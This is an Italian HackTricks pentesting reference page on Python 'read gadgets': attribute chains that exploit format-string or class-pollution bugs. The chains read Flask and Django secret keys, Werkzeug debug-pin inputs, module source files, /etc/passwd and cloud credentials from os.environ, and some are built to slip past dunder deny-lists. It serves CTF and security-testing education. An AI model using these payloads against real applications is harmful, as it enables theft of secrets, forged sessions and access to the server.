# <span class="translation-source-anchor" id="python-internal-read-gadgets"></span>Gadget di lettura interni di Python

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Informazioni di base

Vulnerabilità diverse, come [**le stringhe di formato di Python**](bypass-python-sandboxes/index.html#python-format-string) o [**la contaminazione delle classi**](class-pollution-pythons-prototype-pollution.md), potrebbero consentirti di **leggere i dati interni di Python, senza però poter eseguire codice**. Pertanto, un pentester dovrà sfruttare al massimo questi permessi di lettura per **ottenere privilegi sensibili e aumentare l'impatto della vulnerabilità**.

### <span class="translation-source-anchor" id="flask---read-secret-key"></span>Flask - Lettura della chiave segreta

La pagina principale di un'applicazione Flask probabilmente contiene l'oggetto globale **`app`** , in cui è configurato questo **segreto**.

```python
app = Flask(__name__, template_folder='templates')
app.secret_key = '(:secret:)'
```

In questo caso è possibile accedere a questo oggetto usando un qualsiasi gadget per **accedere agli oggetti globali** dalla [**pagina sull'aggiramento delle sandbox di Python**](bypass-python-sandboxes/index.html).

Nel caso in cui **la vulnerabilità si trovi in un file Python diverso**, ti serve un gadget che attraversi i file fino a raggiungere quello principale, per **accedere all'oggetto globale `app.secret_key`** e poter [**aumentare i privilegi** conoscendo questa chiave](../../network-services-pentesting/pentesting-web/flask.md#flask-unsign).

Un payload come questo, [tratto da questo writeup](https://ctftime.org/writeup/36082):<sup>[[3]](#references)</sup>

```python
__init__.__globals__.__loader__.__init__.__globals__.sys.modules.__main__.app.secret_key
```

Usa questo payload per **leggere `app.secret_key`**. Se il bug originale consente anche di scrivere (ad esempio tramite contaminazione delle classi), lo stesso percorso può essere usato per sostituirla e firmare cookie Flask con privilegi maggiori.

### <span class="translation-source-anchor" id="werkzeug---machine_id-and-node-uuid"></span>Werkzeug - machine_id e UUID del nodo

[**Usando questi payload tratti da questo writeup**](https://vozec.fr/writeups/tweedle-dum-dee/) potrai accedere a **machine_id** e all'**UUID** del nodo, che sono i **dati privati** necessari per [**generare il pin di Werkzeug**](../../network-services-pentesting/pentesting-web/werkzeug.md) e accedere alla console Python in `/console`, se la **modalità di debug è abilitata**:<sup>[[4]](#references)</sup>

```python
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug]._machine_id}
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug].uuid._node}
```

> [!WARNING]
> Nota che puoi ottenere il **percorso locale del server fino a `app.py`** generando un **errore** nella pagina web, che ti **rivelerà il percorso**.

Se la vulnerabilità si trova in un file Python diverso, consulta il precedente trucco per Flask per accedere agli oggetti dal file Python principale.

### <span class="translation-source-anchor" id="django---secret_key-and-settings-module"></span>Django - SECRET_KEY e modulo delle impostazioni

L'oggetto delle impostazioni di Django viene memorizzato nella cache in `sys.modules` all'avvio dell'applicazione. Anche disponendo solo di primitive di lettura, puoi sottrarre **`SECRET_KEY`**, chiavi di ripiego, credenziali del database o salt per la firma:

```python
# When DJANGO_SETTINGS_MODULE is set (usual case)
sys.modules[os.environ['DJANGO_SETTINGS_MODULE']].SECRET_KEY

# Through the global settings proxy
a = sys.modules['django.conf'].settings
(a.SECRET_KEY, a.SECRET_KEY_FALLBACKS, a.DATABASES, a.SIGNING_BACKEND,
 a.SESSION_ENGINE, a.SESSION_SERIALIZER)
```

Se il gadget vulnerabile si trova in un altro modulo, esamina prima le variabili globali:

```python
__init__.__globals__['sys'].modules['django.conf'].settings.SECRET_KEY
```

`SECRET_KEY_FALLBACKS` è prezioso quanto l'attuale `SECRET_KEY`: continua a convalidare i vecchi valori firmati durante la rotazione.<sup>[[1]](#references)</sup> Sottrai anche `SESSION_ENGINE` e `SESSION_SERIALIZER` per determinare rapidamente se l'impatto si limita alla falsificazione dei cookie o se è più grave. Per i dettagli sull'impatto sul web, consulta la [**pagina di pentesting di Django**](../../network-services-pentesting/pentesting-web/django.md).

### <span class="translation-source-anchor" id="module-loader-gadgets---read-source-code-and-files"></span>Gadget del loader dei moduli: lettura del codice sorgente e dei file

I moduli Python caricati conservano solitamente un `__loader__`. I loader basati su file espongono spesso `get_source()` e `get_data()`, primitive di **sola lettura** ideali quando puoi già raggiungere un oggetto modulo ma non `open()`:

```python
m = __init__.__globals__['sys'].modules['__main__']
m.__loader__.get_source(m.__name__)   # source of app.py / __main__
m.__loader__.get_data(m.__file__)     # raw bytes of the same file
```

È molto utile per scaricare **moduli di configurazione, blueprint, file helper o route nascoste** e recuperare chiavi API, DSN, percorsi dei flag o ulteriori punti di ingresso per gadget.

Se disponi solo dell’enumerazione delle sottoclassi, cerca il loader per nome invece di codificare un indice:

```python
# unbound call: first argument acts as a dummy self
[c for c in object.__subclasses__() if c.__name__ == 'FileLoader'][0].get_data('.', '/etc/passwd')
```

### <span class="translation-source-anchor" id="generator--coroutine-frame-globals"></span>Globali dei frame di generatori / coroutine

Se puoi creare o raggiungere un oggetto generatore/coroutine, il suo frame può esporre le variabili globali **senza bisogno di alcun gadget di funzione `__globals__`**. È utile contro i filtri che bloccano solo i nomi dunder e ignorano attributi dei frame come `gi_frame`, `ag_frame`, `cr_frame` o `f_globals`:

```python
(_ for _ in ()).gi_frame.f_globals['__builtins__']
(_ for _ in ()).gi_frame.f_globals['sys'].modules['os'].environ
```

Una volta ottenute le variabili globali del frame, procedi esattamente come con gli altri gadget (`sys.modules`, oggetti di configurazione, `os.environ` ecc.). I recenti sandbox escape continuano a riscoprire questo metodo perché `gi_frame` e `f_globals` non sono attributi dunder e spesso superano le deny-list ingenue.

### <span class="translation-source-anchor" id="environment-variables--cloud-creds-via-loaded-modules"></span>Variabili d’ambiente / credenziali cloud tramite moduli caricati

Molti jail importano ancora `os` o `sys` da qualche parte. Puoi sfruttare qualsiasi funzione raggiungibile `__init__.__globals__` per arrivare al modulo `os` già importato e scaricare le **variabili d’ambiente** che contengono token API, chiavi cloud o flag:

```python
# Classic os._wrap_close subclass index may change per version
cls = [c for c in object.__subclasses__() if 'os._wrap_close' in str(c)][0]
cls.__init__.__globals__['os'].environ['AWS_SECRET_ACCESS_KEY']
```

Se l’indice delle sottoclassi è filtrato, usa i loader:

```python
__loader__.__init__.__globals__['sys'].modules['os'].environ['FLAG']
```

Spesso le variabili d’ambiente sono gli unici segreti necessari per passare dalla lettura alla compromissione completa (chiavi IAM cloud, URL di database, chiavi di firma ecc.).

### <span class="translation-source-anchor" id="django-unicorn-class-pollution-cve-2025-24370"></span>Class pollution in Django-Unicorn (CVE-2025-24370)

`django-unicorn` ([**GHSA-g9wf-5777-gq43**](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43), versioni interessate `<0.61.0`) consentiva la **class pollution** tramite richieste di componenti appositamente costruite. Un percorso di proprietà come `__init__.__globals__` poteva raggiungere le variabili globali del modulo del componente e i moduli importati; l’avviso dimostra la sovrascrittura di `SECRET_KEY` di Django e dei valori in `os.environ`, anziché un exploit di sola lettura.<sup>[[5]](#references)</sup> Se un bug distinto consente l’accesso in lettura allo stesso grafo di oggetti, tali variabili globali possono esporre configurazione e credenziali senza richiedere l’esecuzione di codice.

### <span class="translation-source-anchor" id="gadget-collections-for-chaining"></span>Raccolte di gadget per il chaining

Le ricerche recenti sui CTF e sui pyjail mostrano catene di lettura affidabili costruite usando solo l’accesso agli attributi e l’enumerazione delle sottoclassi. Elenchi mantenuti dalla community, come [**pyjailbreaker**](https://github.com/jailctf/pyjailbreaker), catalogano centinaia di gadget minimi che puoi combinare per spostarti dagli oggetti a `__globals__`, `sys.modules` e infine ai dati sensibili.<sup>[[2]](#references)</sup> Preferisci le **ricerche basate su attributi/nomi** agli indici grezzi delle sottoclassi, perché la posizione di `os._wrap_close`, `FileLoader`, `warnings.catch_warnings`, ecc. cambia tra le versioni di Python e in presenza di librerie aggiuntive importate.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Documentazione Django sulla firma crittografica](https://docs.djangoproject.com/en/6.0/topics/signing/)
- [2] [pyjailbreaker – wiki di gadget per sandbox Python](https://github.com/jailctf/pyjailbreaker)
- [3] [CTFtime.org / idekCTF 2022 / task manager / write-up](https://ctftime.org/writeup/36082)
- [4] [Tweedle Dum & Dee – write-up FCSC 2023](https://vozec.fr/writeups/tweedle-dum-dee/)
- [5] [Vulnerabilità di class pollution in Django-Unicorn, che può causare RCE, XSS, DoS e bypass dell’autenticazione (GHSA-g9wf-5777-gq43)](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43)

{{#include ../../banners/hacktricks-training.md}}
